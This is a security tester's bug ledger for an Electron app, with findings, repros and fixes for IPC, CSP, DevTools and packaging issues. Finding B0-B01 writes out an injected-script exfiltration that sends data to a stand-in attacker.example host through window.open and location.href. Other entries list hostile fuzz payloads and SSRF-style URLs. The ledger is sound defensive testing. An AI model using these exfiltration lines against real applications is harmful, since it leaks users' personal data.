# M0: Tester B (security) bug ledger

Scope: Electron hardening (SECURITY §4.4), IPC router/preload fuzzing, production CSP/build, packaging,
supply chain, repo hygiene. Tested on macOS arm64, Electron 45.3.0, with a packaged `--mac dir` build
in a clean path. Every finding has a test marked `test.fails` / `test.fail` with its id, so the suites stay green.

## B0-B01 — Any https URL from the renderer opens in the system browser with no gesture, confirmation or rate limit (CSP exfiltration bypass)
- Severity: Medium
- Module: src/main (src/main/index.ts:31-35, 55-58, 61-64)
- Found by: tester-B · Status: fixed (eb34283)
- Repro: `tests/e2e/security.spec.ts` › "B0-B01: programmatic navigation/window.open does not silently open the system browser". Injected script runs `window.open('https://attacker.example/c?d=<data>')` six times in a loop, then `location.href = 'https://attacker.example/nav?d=secret'`.
- Expected / Actual: CSP `connect-src 'self'` blocks fetch/XHR/beacon/WebSocket/img to other hosts (verified), so a renderer XSS (M3 renders job descriptions) should have no route off the machine. Opening an external link should need a real user click on a link, and either a confirmation or a rate limit. / `will-navigate` and `setWindowOpenHandler` send every https URL straight to `shell.openExternal`. The recorder caught all 7 URLs, query strings included, with no user action. Injected script can send resume, profile or salary data to any host through the user's browser, and can flood the browser with tabs. Possible fix: route external opens through a dedicated main-side path that requires a user gesture (or a confirm dialog showing the host). Treat programmatic `location` changes as plain denies, not as "open externally".

## B0-B02 — DevTools are reachable in the packaged production app
- Severity: Low
- Module: src/main (src/main/index.ts:76-89; no `Menu` is set anywhere)
- Found by: tester-B · Status: fixed (eb34283)
- Repro: `ROZGAR_PACKAGED_EXE=<packaged exe> npx playwright test packaged` › "B0-B02". By hand: package with `npx electron-builder --mac dir --arm64 -c.directories.output=/tmp/pkg`, launch, then View › Toggle Developer Tools (Alt+Cmd+I).
- Expected / Actual: production builds disable DevTools (`webPreferences.devTools: !app.isPackaged`) and replace the default menu (no `toggleDevTools` role). / In the packaged app `app.isPackaged === true`, the default menu still has `toggledevtools`, and `webContents.openDevTools()` opens. Anyone at the keyboard, or a user talked into pasting a snippet (self-XSS), gets a console with the full `window.rozgar` bridge (`secrets.set`, `data.export`, `data.wipe`, …). Low, because local access is already a residual risk (§6). It does break the "renderer = least privilege" principle in shipped builds.

## B0-B03 — Install paths containing `[`, `]` or `~` make every IPC call fail with FORBIDDEN_SENDER
- Severity: Medium
- Module: src/main (src/main/index.ts:13, src/main/security.ts:36-37)
- Found by: tester-B · Status: fixed (eb34283)
- Repro: `tests/e2e/security.spec.ts` › "install path with special characters" › `B0-B03 [brackets]` and `B0-B03 tilde~`. These copy the built `out/` into such a directory and call `ping`. Unit repro: `tests/security/urls-and-sender.test.ts` › "B0-B03".
- Expected / Actual: the app's own page is trusted wherever it is installed. / main builds the expected URL with Node's `pathToFileURL`, which encodes `[`→`%5B`, `]`→`%5D` and `~`→`%7E`. Chromium leaves these characters raw in `frame.url`. `URL.pathname` does not normalise percent-encoding, so the exact compare fails. The page loads but every `window.rozgar.*` call rejects with `RozgarIpcError:FORBIDDEN_SENDER`. It fails closed, so this is not a security hole, but the app is unusable. `~` is common in Windows 8.3 short paths (e.g. `C:\Users\MUNEEB~1\…`). I couldn't check Windows directly. Possible fix: compare decoded paths (`fileURLToPath` on both sides, case-folded on win32), or record the URL main actually loaded (`did-finish-load` → `webContents.getURL()`).

## B0-B04 — App renders a blank error page when the install path contains `%`
- Severity: Low
- Module: src/main (src/main/index.ts:102)
- Found by: tester-B · Status: fixed (eb34283)
- Repro: `tests/e2e/security.spec.ts` › "install path with special characters" › `B0-B04 pct%41`.
- Expected / Actual: the renderer loads from any directory. / `win.loadFile(path)` does not escape `%` in the path, so `…/pct%41/…` resolves to `…/pctA/…` and the window shows `chrome-error://chromewebdata/`. Possible fix: `win.loadURL(pathToFileURL(indexPath).href)`, the same URL the sender check uses (fix this together with B0-B03).

## B0-B05 — INVALID_INPUT issues echo attacker-supplied keys verbatim and have no size bound
- Severity: Low
- Module: src/main/ipc (src/main/ipc/router.ts:58-69)
- Found by: tester-B · Status: fixed (f4389e4)
- Repro: `tests/security/ipc-fuzz.test.ts` › "B0-B05". `dispatch('jobs.list', ev, {<100k unknown keys>})`. With 1M keys the response is about 12.9 MB.
- Expected / Actual: `IpcError.issues` carries "paths + messages only, never the rejected values" (ipc-channels.ts:62), and the envelope stays small. / zod's `unrecognized_keys` message is `Unrecognized keys: "k0", "k1", …`, which lists every unknown key. `MAX_ISSUES` caps the number of issues but not the length of a message. Input content is echoed back, and whoever logs `err.message` later (§4.11) gets an unbounded string. Possible fix: map `unrecognized_keys` to a fixed message (e.g. `Unrecognized key(s)`) and truncate `message`/`path` to about 200 chars.

## B0-B06 — Router can still throw raw across IPC (output validation and onInternalError are outside the try)
- Severity: Medium
- Module: src/main/ipc (src/main/ipc/router.ts:116, 120)
- Found by: tester-B · Status: fixed (f4389e4)
- Repro: `tests/security/ipc-fuzz.test.ts` › the two "B0-B06" tests: (a) a handler returns an object whose getter throws (e.g. a lazy DB row or class instance), (b) `onInternalError` itself throws (logger hits a full disk or EPIPE).
- Expected / Actual: M0 card: "IPC router … returns a typed error, never throws raw". / In both cases `dispatch` rejects. `ipcMain.handle` then sends `Error invoking remote method '<ch>': Error: <message>` to the renderer, so the internal error message (which could include paths or SQL) reaches the renderer and bypasses the `INTERNAL` envelope. Possible fix: wrap output parsing and the `onInternalError` call in try/catch and return `fail('INTERNAL', 'Internal error')`. A final catch-all in `register()` would also work.

## Verified OK (no bug)
- `sandbox`/`contextIsolation`/`nodeIntegration*`/`webSecurity`/`webviewTag:false` are set, and `app.enableSandbox()` is called. The renderer has no `require`/`process`/`Buffer`/`ipcRenderer`. `window.rozgar` is frozen, and each method wraps a single `invoke`.
- Subframes (`srcdoc`, `about:blank`, `data:`) get no bridge, and the sender check requires the main frame of a window we created plus an exact URL. Top-level `file:`, `data:`, `https:` and `javascript:` navigations are all blocked (javascript: by CSP).
- `window.open` with `file:`, `javascript:`, `smb:`, `http:` or credentialed URLs never reaches `openExternal`. IDN hosts are passed on in punycode.
- Permission requests (notifications, mic, geolocation, …) are all denied.
- The production `out/renderer/index.html` CSP is strict (`'self'` only, no inline, no dev origin). The header CSP (with `frame-ancestors 'none'`) is also applied to `file://` responses: `onHeadersReceived` fires for them (checked live).
- Packaged app: `ELECTRON_RENDERER_URL` is ignored. The asar contains only `out/**`, `package.json` and the zod/drizzle-orm runtime deps. There are no `.map` files, tests, docs, `.env` or fixtures.
- IPC fuzzing (25 channels × 22 hostile payloads: `__proto__`/`constructor` keys, 8 MB strings, 50k-deep nesting, Date/Map/Set/typed arrays/null-prototype objects, 1M-element arrays) found no prototype pollution, no value echo, no stack traces, and everything resolved in under 2 s. Handlers always receive plain `Object.prototype` objects.
- `npm audit --omit=dev`: 0 vulnerabilities. Every dependency is pinned exactly. Lockfile v3: every package comes from registry.npmjs.org with an sha512 integrity hash. Install scripts run only for dev-only esbuild, fsevents and electron-winstaller.
- Repo: no secrets, keys, `.env`, DB files or personal data in any commit (the only email is the git author metadata). `.gitignore` covers what the card requires.

## Notes (hardening suggestions, not bugs)
1. **Dev-server URL not restricted to loopback** (src/main/index.ts:9-13). In any unpackaged run (including `npm run test:e2e`'s built app) `ELECTRON_RENDERER_URL` is trusted for any origin, and that origin gets the preload bridge and passes the sender check. Accept only `http://localhost|127.0.0.1:<port>`.
2. **Trusted Types before M3.** Add `require-trusted-types-for 'script'` (plus a DOMPurify policy) to the CSP, so that a sanitizer slip in job-description rendering can't become DOM XSS.
3. **SSRF-shaped inputs in the contracts.** `HttpsUrlSchema` (used by `ingest.portfolio` and `profile.links`) accepts `https://user:pw@…`, `https://127.0.0.1`, `https://169.254.169.254`, `https://localhost:631`. `isSafeExternalUrl` also allows loopback and private hosts. The M2 HTTP client should reject credentials and loopback/private/link-local targets, and should check the resolved IP, not just the hostname.
4. **Packaged footprint.** `drizzle-orm` is a runtime dependency, but main does not import it in M0 (`out/main/index.js` imports only electron, node:path, node:url, zod), yet it ships about 1,500 files. zod ships its `src/*.ts`. Consider `files` exclusions (`!**/node_modules/**/{src,*.md,*.d.ts,*.d.cts}`) and keeping drizzle out until the driver lands.
5. **npm audit (dev only):** 19 moderate advisories. They are esbuild ≤0.24 under drizzle-kit's `@esbuild-kit/*` (a dev-server CORS advisory that doesn't apply, since drizzle-kit never serves) and minimatch ReDoS under eslint and electron-builder. None of them ship in the app. Recheck when drizzle-kit drops `@esbuild-kit`. Separately, the preload drops `issues` when it formats errors, so the renderer can't show field-level validation messages (functional, not security).

## Could not verify
- Windows behaviour (B0-B03 with 8.3 `~` paths, drive-letter case, backslashes). Only macOS was tested.
- Fuses, ASAR integrity, signing: M1 scope, not tested. Without fuses, `--inspect` and `ELECTRON_RUN_AS_NODE` give full Node access to the packaged app, which is expected until M1.
- `npm run dist:mac` in the repo path (known limitation: `&` in "N&U Projects"). I packaged with `--mac dir` into the scratchpad instead.
